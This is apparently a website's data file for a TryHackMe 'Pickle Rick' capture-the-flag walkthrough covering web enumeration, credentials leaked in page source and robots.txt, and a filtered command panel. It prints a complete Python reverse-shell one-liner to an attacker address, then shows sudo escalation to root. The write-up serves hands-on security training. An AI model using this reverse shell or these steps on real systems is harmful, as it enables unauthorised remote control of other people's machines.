// Pickle Rick (TryHackMe). Flags/answers are hidden (blurred in screenshots); IPs are left as they were.
import { term, fig, why, step, hidden } from "../helpers.mjs";

const T = { who: "shell", host: "ip-10-49-167-173" };   // the reverse shell on the target
const K = { cwd: "~/THM/pickle-rick" };                 // my machine

export default {
  slug: "pickle-rick",
  title: "Pickle Rick",
  platform: "TryHackMe",
  diff: "easy",
  os: "Linux · Web",
  date: "2026-11-23",
  room: "https://tryhackme.com/room/picklerick",
  tools: ["nmap", "gobuster", "curl", "DevTools", "revshells.com", "netcat"],
  tags: ["web", "source-code", "command-injection", "reverse-shell", "sudo"],
  path: ["HTML comment (user)", "robots.txt (password)", "command panel", "Python reverse shell", "sudo NOPASSWD ALL", "root"],
  summary: "Pickle Rick is a TryHackMe web machine. I found a username in the page source and a password in robots.txt, which opened a command panel on the site. The panel blocked some commands, so I sent a Python reverse shell through it and got a shell as www-data. The web user could run anything as root with sudo, which gave me the last ingredient.",
  description: "TryHackMe Pickle Rick walkthrough: HTML comment and robots.txt credentials, a filtered web command panel turned into a Python reverse shell, and sudo NOPASSWD to root.",
  banner: "/images/pickle-rick/room.webp",
  sections: [
    { id: "q1", h: "Q1. What is the first ingredient?", body:
      step(1, "Scan all ports",
        term({ ...K, cmds: ["nmap -sVC -p- -Pn -T4 rick.thm"], out:
`PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11
<span class="hl">80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))</span>
|_http-title: Rick is sup4r cool` }) +
        "<p>Only SSH and a web server are open. I have no credentials for SSH, so I start with the website.</p>") +

      step(2, "Read the home page source",
        "<p>The page says Rick forgot his password. I open DevTools and find an HTML comment at the bottom of the page with a username.</p>" +
        fig("/images/pickle-rick/html-comment.webp", "DevTools: the username is left in a comment.")) +

      step(3, "Brute-force directories and files",
        term({ ...K, cmds: [
`gobuster dir -u http://rick.thm \\
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \\
  -x php,txt,js,bak,html`], out:
`index.html   (Status: 200) [Size: 1062]
<span class="hl">login.php    (Status: 200) [Size: 882]</span>
assets       (Status: 301) [--> http://rick.thm/assets/]
portal.php   (Status: 302) [--> /login.php]
<span class="hl">robots.txt   (Status: 200) [Size: 17]</span>` }) +
        "<p><code>login.php</code> is the login page, and <code>portal.php</code> sends me back to it, so it needs a session.</p>") +

      step(4, "Read robots.txt",
        term({ ...K, cmds: ["curl http://rick.thm/robots.txt"], out: "Wubbalubbadubdub" }) +
        "<p>No paths, just one odd word. I keep it as a password guess.</p>") +

      step(5, "Log in and test the command panel",
        "<p>I log in at <code>login.php</code> with <code>R1ckRul3s</code> / <code>Wubbalubbadubdub</code>. It opens <code>portal.php</code>, a \"Command Panel\". I run <code>whoami</code> first.</p>" +
        fig("/images/pickle-rick/panel-whoami.webp", "The panel runs my command as www-data.") +
        "<p>The answer is <code>www-data</code>, so I can run commands on the server.</p>") +

      step(6, "List the web root",
        "<p>I run <code>ls -la</code> in the panel.</p>" +
        fig("/images/pickle-rick/panel-ls.webp", "The first ingredient file and clue.txt sit in the web root.")) +

      step(7, "Try to read the files (dead end)",
        "<p>I try <code>cat Sup3rS3cretPickl3Ingred.txt</code> and <code>cat clue.txt</code>.</p>" +
        fig("/images/pickle-rick/panel-cat-disabled.webp", "\"Command disabled\": the panel blocks cat.") +
        "<p>The panel filters <code>cat</code>, so I need a real shell.</p>") +

      step(8, "Check for Python",
        term({ who: "panel", cmds: ["which python3"], out: "/usr/bin/python3" }) +
        "<p>Python 3 is installed, so a Python reverse shell will work.</p>") +

      step(9, "Start a listener and send a reverse shell",
        "<p>On my machine I start a listener:</p>" +
        term({ cmds: ["nc -lvnp 1234"], out: "listening on [any] 1234 ..." }) +
        "<p>In the command panel I send a Python reverse shell (revshells.com, Python3 #2):</p>" +
        term({ who: "panel", wrap: true, cmds: [`python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.137.189",1234));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("bash")'`] }) +
        "<p>The listener catches the shell:</p>" +
        term({ cmds: ["nc -lvnp 1234"], out:
`listening on [any] 1234 ...
connect to [192.168.137.189] from (UNKNOWN) [10.49.167.173] 33144
www-data@ip-10-49-167-173:/var/www/html$ whoami
www-data` }) +
        why("The filter only checks the text typed into the panel. Python is not blocked, and it opens a socket to me with bash attached. In that shell there is no filter, so <code>cat</code> works again.")) +

      step(10, "Read the first ingredient",
        term({ ...T, cwd: "/var/www/html", cmds: ["cat Sup3rS3cretPickl3Ingred.txt"], out: hidden(10) }))
    },

    { id: "q2", h: "Q2. What is the second ingredient?", body:
      step(1, "Read the clue",
        term({ ...T, cwd: "/var/www/html", cmds: ["cat clue.txt"], out: "Look around the file system for the other ingredient." }) +
        "<p>The clue points to the file system.</p>") +

      step(2, "Look in the home folders",
        term({ ...T, mark: ["rick  ubuntu", "'second ingredients'"], cmds: [{ c: "cd /", cwd: "/var/www/html" }, { c: "ls", cwd: "/", out:
`bin   home            lib64       opt   sbin  tmp      vmlinuz.old
boot  initrd.img      lost+found  proc  snap  usr
dev   initrd.img.old  media       root  srv   var
etc   lib             mnt         run   sys   vmlinuz` }, { c: "cd home", cwd: "/" }, { c: "ls", cwd: "/home", out: "rick  ubuntu" },
          { c: "cd rick", cwd: "/home" }, { c: "ls", cwd: "/home/rick", out: "'second ingredients'" }] }) +
        "<p>Two users, rick and ubuntu. Rick's home has one file with a space in its name.</p>") +

      step(3, "Read the file with quotes",
        term({ ...T, cwd: "/home/rick", cmds: [{ c: "cat second ingredients", out:
`cat: second: No such file or directory
cat: ingredients: No such file or directory` }, { c: "cat 'second ingredients'", out: hidden(10) }] }) +
        "<p>Without quotes, bash splits the name into two files and both fail. With quotes it works.</p>")
    },

    { id: "q3", h: "Q3. What is the last ingredient?", body:
      step(1, "Try to open /root",
        term({ ...T, cwd: "/", mark: ["2024 root", "Permission denied"], cmds: [{ c: "pwd", out: "/" }, { c: "ls -l", out:
`total 104
drwxr-xr-x   2 root root 12288 Jul 11  2024 bin
drwxr-xr-x   3 root root  4096 Jul 11  2024 boot
drwxr-xr-x  16 root root  3240 Nov 23 17:52 dev
drwxr-xr-x 109 root root 12288 Nov 23 17:52 etc
drwxr-xr-x   4 root root  4096 Feb 10  2019 home
lrwxrwxrwx   1 root root    30 Jul 11  2024 initrd.img -&gt; boot/initrd.img-5.4.0-1103-aws
lrwxrwxrwx   1 root root    30 Jul 11  2024 initrd.img.old -&gt; boot/initrd.img-4.4.0-1128-aws
drwxr-xr-x  25 root root  4096 Jul 11  2024 lib
drwxr-xr-x   2 root root  4096 Jul 11  2024 lib64
drwx------   2 root root 16384 Nov 14  2018 lost+found
drwxr-xr-x   2 root root  4096 Jul 11  2024 media
drwxr-xr-x   2 root root  4096 Nov 14  2018 mnt
drwxr-xr-x   2 root root  4096 Nov 14  2018 opt
dr-xr-xr-x 180 root root     0 Nov 23 17:52 proc
drwx------   4 root root  4096 Jul 11  2024 root
drwxr-xr-x  32 root root  1020 Nov 23 18:51 run
drwxr-xr-x   2 root root 12288 Jul 11  2024 sbin
drwxr-xr-x   8 root root  4096 Jul 11  2024 snap
drwxr-xr-x   2 root root  4096 Nov 14  2018 srv
dr-xr-xr-x  13 root root     0 Nov 23 17:52 sys
drwxrwxrwt   2 root root  4096 Nov 23 17:52 tmp
drwxr-xr-x  11 root root  4096 Jul 11  2024 usr
drwxr-xr-x  14 root root  4096 Feb 10  2019 var
lrwxrwxrwx   1 root root    27 Jul 11  2024 vmlinuz -&gt; boot/vmlinuz-5.4.0-1103-aws
lrwxrwxrwx   1 root root    27 Jul 11  2024 vmlinuz.old -&gt; boot/vmlinuz-4.4.0-1128-aws` },
          { c: "cd root", out: "bash: cd: root: Permission denied" }] }) +
        "<p><code>/root</code> is <code>drwx------</code> (root only), so <code>cd</code> fails with Permission denied.</p>" +
        "<p>The last ingredient is probably in <code>/root</code>, and only root can open it.</p>") +

      step(2, "Check SUID sudo (dead end)",
        term({ ...T, cwd: "/", cmds: ["find / -perm -4000 2>/dev/null | grep sudo"], out:
`/snap/core/17200/usr/bin/sudo
/snap/core20/2318/usr/bin/sudo
/snap/core18/2829/usr/bin/sudo
/usr/bin/sudo` }) +
        "<p>The three <code>/snap</code> copies come from read-only snap images and are normal. SUID on sudo is normal too, so this tells me nothing about my sudo rights.</p>") +

      step(3, "List my sudo rights",
        term({ ...T, cwd: "/", mark: ["NOPASSWD: ALL"], cmds: ["sudo -l"], out:
`Matching Defaults entries for www-data on ip-10-49-167-173:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin\\:/snap/bin

User www-data may run the following commands on ip-10-49-167-173:
    (ALL) NOPASSWD: ALL` }) +
        "<p><code>www-data</code> can run any command as root with no password.</p>" +
        why("sudo follows the sudoers rules, not the file permissions. A <code>NOPASSWD: ALL</code> rule for the web user means any command injection on the site is already full root.")) +

      step(4, "Read /root with sudo",
        term({ ...T, cwd: "/", mark: ["3rd.txt"], cmds: [{ c: "sudo ls -la /root", out:
`total 36
drwx------  4 root root 4096 Jul 11  2024 .
drwxr-xr-x 23 root root 4096 Nov 23 17:52 ..
-rw-------  1 root root  168 Jul 11  2024 .bash_history
-rw-r--r--  1 root root 3106 Oct 22  2015 .bashrc
-rw-r--r--  1 root root  161 Jan  2  2024 .profile
drwx------  2 root root 4096 Feb 10  2019 .ssh
-rw-------  1 root root  702 Jul 11  2024 .viminfo
-rw-r--r--  1 root root   29 Feb 10  2019 3rd.txt
drwxr-xr-x  4 root root 4096 Jul 11  2024 snap` }, { c: "sudo cat /root/3rd.txt", out: "3rd ingredients: " + hidden(8) }] }))
    }
  ]
};
